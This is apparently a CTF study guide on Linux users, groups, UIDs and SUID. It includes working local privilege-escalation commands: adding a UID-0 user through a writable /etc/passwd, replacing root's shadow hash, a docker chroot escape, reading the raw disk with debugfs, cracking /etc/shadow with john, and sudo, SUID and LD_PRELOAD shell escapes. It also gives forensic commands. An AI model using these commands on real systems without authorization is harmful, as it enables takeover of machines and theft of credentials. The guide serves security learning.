## Linux User & Group Management for CTF

### Why This Matters in CTF

User and group management is foundational to privilege escalation, forensics, and misconfiguration exploitation. In CTF challenges, understanding how Linux controls identity and access lets you recognize when a misconfigured SUID binary, a world-writable `/etc/passwd`, or a suspicious group membership is your path to root. It also applies to forensic investigation — reconstructing who did what, and when.

---

### The Linux Identity Model

Every process and file in Linux operates under an identity defined by numeric IDs:

- **UID (User ID):** Identifies a user. `root` = 0.
- **GID (Group ID):** Identifies a group. The primary group of a user.
- **Supplementary groups:** Additional groups a user belongs to, granting extra permissions.

The kernel enforces access decisions using these IDs — not usernames. Usernames are a human-readable layer resolved by `/etc/passwd`.

### Core Identity Files

**`/etc/passwd`** — One line per user:

```
username:x:UID:GID:comment:home_dir:shell
```

- The `x` in field 2 means the password hash is stored in `/etc/shadow`.
- If field 2 contains an actual hash (or is empty), password auth may be weak or bypassed.
- Shell field `/bin/bash` vs `/usr/sbin/nologin` vs `/bin/false` controls login capability.

**`/etc/shadow`** — Password hashes, restricted to root (and `shadow` group):

```
username:$algorithm$salt$hash:last_change:min:max:warn:inactive:expire:
```

- `$1$` = MD5, `$5$` = SHA-256, `$6$` = SHA-512, `$y$` = yescrypt
- An empty second field means no password required — direct login possible.
- A `!` or `*` prefix means the account is locked.

**`/etc/group`** — Group definitions:

```
groupname:x:GID:member1,member2,...
```

**`/etc/gshadow`** — Group passwords and administrators (rarely relevant, occasionally exploitable).

---

### Viewing Identity

```bash
id
```

Shows current user's UID, GID, and all supplementary group memberships.

```bash
whoami
```

Resolves current effective UID to a username.

```bash
id username
```

Shows identity info for any user — useful when enumerating other accounts.

```bash
groups username
```

Lists all groups a user belongs to.

```bash
cat /etc/passwd
```

Full user list. Look for: UID 0 accounts besides root, non-standard shells, unusual home directories.

```bash
cat /etc/group
```

Full group list. Look for: membership in `sudo`, `docker`, `disk`, `lxd`, `adm`, `shadow` — all are known privesc vectors.

---

### User Management Commands

```bash
useradd -m -s /bin/bash -u 1337 -G sudo newuser
```

- `-m` — creates home directory
- `-s /bin/bash` — sets login shell
- `-u 1337` — assigns specific UID
- `-G sudo` — adds to supplementary group `sudo`

```bash
usermod -aG docker adrian
```

- `-a` — append (without this, `-G` replaces all supplementary groups — a destructive footgun)
- `-G docker` — adds to the `docker` group

```bash
userdel -r olduser
```

- `-r` — removes home directory and mail spool; without it, orphaned files remain (forensically significant)

```bash
passwd username
```

Sets or changes a password interactively. Root can change any user's password without knowing the current one.

```bash
chage -l username
```

Shows password aging policy — useful in forensics to understand account lifecycle.

---

### Group Management Commands

```bash
groupadd -g 1500 ctfteam
```

- `-g 1500` — assigns a specific GID

```bash
groupmod -n newname oldname
```

Renames a group without changing its GID or memberships.

```bash
groupdel groupname
```

Deletes a group. Files previously owned by that GID become "orphaned" — they display numerically and can be found with `find`.

---

### Real and Effective UIDs

Every process carries multiple UIDs:

|Field|Meaning|
|---|---|
|**RUID** (Real UID)|Who launched the process|
|**EUID** (Effective UID)|What privileges the process runs with|
|**SUID** (Saved UID)|Allows temporary privilege drop and restore|

This distinction is central to SUID exploitation. When a binary has the SUID bit set and is owned by root, its EUID becomes 0 regardless of who executes it.

```bash
find / -perm -4000 -type f 2>/dev/null
```

- `-perm -4000` — matches files with the SUID bit set (octal 4000)
- `-type f` — only regular files
- `2>/dev/null` — suppresses permission errors on unreadable directories

```bash
find / -perm -2000 -type f 2>/dev/null
```

Finds SGID binaries — same concept but applies group identity of the file's owning group to the process.

---

### CTF-Relevant Privilege Escalation Vectors via User/Group Misconfiguration

#### Writable `/etc/passwd`

If `/etc/passwd` is world-writable, you can add a new root user directly:

```bash
# Generate a password hash
openssl passwd -1 -salt ctf password123
# Output: $1$ctf$<hash>

# Append a new root-equivalent user
echo 'r00t:$1$ctf$<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd

# Switch to it
su r00t
```

**Why it works:** The kernel resolves UID 0 to root privileges. The username is irrelevant — assigning UID 0 grants full root access. Password field is read directly from `/etc/passwd` if shadow is not in use or if passwd takes precedence.

#### Writable `/etc/shadow`

If readable and writable, replace root's hash:

```bash
openssl passwd -6 -salt ctf newpass
# Replace root's hash field in /etc/shadow with the output
su root
```

#### `docker` Group Membership

[Inference] Members of the `docker` group can trivially escape to root — behavior depends on Docker version and configuration, but this is a well-documented and widely reproduced pattern:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

- `-v /:/mnt` — mounts the host's root filesystem into the container at `/mnt`
- `--rm` — removes the container after exit
- `chroot /mnt sh` — changes root to the host filesystem, giving a shell with host root context

#### `lxd` Group Membership

Similar to Docker. [Inference] Likely allows container escape to host root via image import abuse — behavior may vary by version.

#### `disk` Group Membership

Grants raw access to block devices. Direct filesystem read without permission checks:

```bash
debugfs /dev/sda1
```

Allows reading arbitrary files including `/etc/shadow` by accessing disk blocks directly.

#### `shadow` Group Membership

Allows reading `/etc/shadow` directly — pass hashes to a cracker:

```bash
john /etc/shadow --wordlist=/usr/share/wordlists/rockyou.txt
```

#### `sudo` Group / Sudoers Misconfiguration

```bash
sudo -l
```

Lists what the current user can run as root. Common CTF patterns:

- `NOPASSWD: ALL` — full root without password
- `NOPASSWD: /usr/bin/vim` — GTFOBins escape via `:!/bin/bash`
- `NOPASSWD: /usr/bin/find` — `sudo find . -exec /bin/bash \;`

---

### Forensics: Reconstructing User Activity

In forensics challenges, user account artifacts help reconstruct a timeline.

```bash
last
```

Reads `/var/log/wtmp` — shows historical login sessions with timestamps and source IPs.

```bash
lastlog
```

Reads `/var/log/lastlog` — shows last login time for every account, including never-logged-in accounts (which may indicate backdoor accounts).

```bash
lastb
```

Reads `/var/log/btmp` — failed login attempts. Reveals brute-force patterns or credential stuffing.

```bash
w
who
```

Show currently logged-in users and their active processes.

```bash
find / -nouser -o -nogroup 2>/dev/null
```

- `-nouser` — files whose UID has no corresponding entry in `/etc/passwd` (orphaned after user deletion)
- `-nogroup` — same for GID

Orphaned files are a forensic indicator that an account existed and was deleted — potentially covering tracks.

---

### Worked CTF Pattern: Enumeration to Escalation

**Scenario:** You have a low-privilege shell. Goal: reach root or find a flag in `/root/`.

```bash
# Step 1: Establish current identity
id
# uid=1001(ctfuser) gid=1001(ctfuser) groups=1001(ctfuser),999(docker)

# Step 2: Note docker group membership — escalation path found
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# Now running as root inside container with full host filesystem access

# Step 3: Read the flag
cat /root/flag.txt
```

**Alternative path — SUID binary:**

```bash
# Find SUID binaries
find / -perm -4000 -type f 2>/dev/null
# /usr/bin/python3.9 appears — unusual

# Check GTFOBins pattern for python SUID
python3.9 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
# -p flag preserves EUID (root) instead of resetting to RUID
```

**Why `-p` matters:** Without `-p`, many shells reset EUID to RUID as a safety measure. The `-p` flag (privileged mode) suppresses this reset, maintaining the elevated EUID granted by the SUID bit.

---

### `/etc/sudoers` Syntax Reference

```
user  host=(runas_user:runas_group)  NOPASSWD:commands
```

```bash
# Full root, no password
ctfuser ALL=(ALL:ALL) NOPASSWD: ALL

# Specific binary only
ctfuser ALL=(root) NOPASSWD: /usr/bin/less

# With environment variable preservation (dangerous)
ctfuser ALL=(root) NOPASSWD: SETENV: /usr/bin/env
```

`SETENV` with `env` is a complete root bypass — you can set `LD_PRELOAD` to inject a shared library into the sudoed process.

---

### UID Ranges and Their Significance

|Range|Conventional Meaning|
|---|---|
|0|root|
|1–99|Statically allocated system accounts|
|100–999|Dynamically allocated system/service accounts|
|1000+|Regular human users|
|65534|`nobody` — no privileges, used by NFS and similar|

In CTF forensics, UIDs outside expected ranges or multiple UID-0 accounts are immediate red flags.

---

### Mermaid: Identity Resolution Flow

```mermaid
flowchart TD
    A[Process executes binary] --> B{SUID bit set?}
    B -- Yes --> C[EUID = file owner UID]
    B -- No --> D[EUID = caller RUID]
    C --> E[Kernel checks EUID for access decisions]
    D --> E
    E --> F{EUID == 0?}
    F -- Yes --> G[Full root access]
    F -- No --> H[DAC: check UID/GID against file permissions]
    H --> I{Permission granted?}
    I -- Yes --> J[Access allowed]
    I -- No --> K[EACCES / Permission denied]
```

---

**Related Topics**

- File permissions and ACLs (chmod, chown, setfacl, umask, sticky bit)
- SUID/SGID/capabilities deep dive and GTFOBins patterns
- `/proc/[pid]/status` — reading process credentials at runtime
- PAM (Pluggable Authentication Modules) — authentication bypass via misconfiguration
- Namespace isolation and UID mapping in containers (user namespaces)
- `sudo` version-specific CVEs (e.g., CVE-2021-3156 Baron Samedit heap overflow)
- `polkit` and `pkexec` exploitation (CVE-2021-4034 PwnKit)
- Credential files: `.bash_history`, `.ssh/authorized_keys`, `.netrc` as forensic artifacts
- Password cracking with John the Ripper and Hashcat against `/etc/shadow`
- Cron jobs running as root — user/group context in scheduled tasks
